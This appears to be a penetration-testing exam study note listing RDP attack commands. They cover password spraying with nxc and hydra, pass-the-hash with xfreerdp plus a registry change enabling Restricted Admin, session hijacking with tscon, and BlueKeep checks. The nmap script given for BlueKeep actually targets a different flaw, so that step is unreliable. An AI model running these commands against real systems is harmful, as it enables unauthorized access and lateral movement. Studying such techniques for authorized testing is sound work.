# RDP Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Password spraying | user list | valid creds |
| 2 | Pass the Hash (Restricted Admin) | admin hash + NLA off | shell |
| 3 | Session hijacking | admin on the host | another user's session |
| 4 | BlueKeep (CVE-2019-0708) | Windows 7 / 2008 unpatched | RCE |

## 1. Password spraying

```shell
nxc rdp <ip> -u <user.list> -p '<password>' --continue-on-success
hydra -L <user.list> -P <pass.list> rdp://<ip>
```

> Check the lockout policy first. RDP logs every failed attempt.

## 2. Pass the Hash (Restricted Admin)

Requires the target to allow Restricted Admin mode and NLA to be off.

```shell
xfreerdp /u:<user> /pth:<nthash> /v:<ip> /cert:ignore
```

> If Restricted Admin is disabled, enable it from an admin shell:
> `reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f`

## 3. Session hijacking

With SYSTEM on the host, take over another user's session.

```cmd
query user
tscon <session-id> /dest:<current-session>
```

## 4. BlueKeep (CVE-2019-0708)

Only on unpatched Windows 7 / Server 2008. Check the version first.

```shell
nmap <ip> -p 3389 --script rdp-vuln-ms12-020
searchsploit bluekeep
```

> Not the OSCP+ default. Use only if the version clearly matches.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3389 RDP/RDP|RDP]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]]
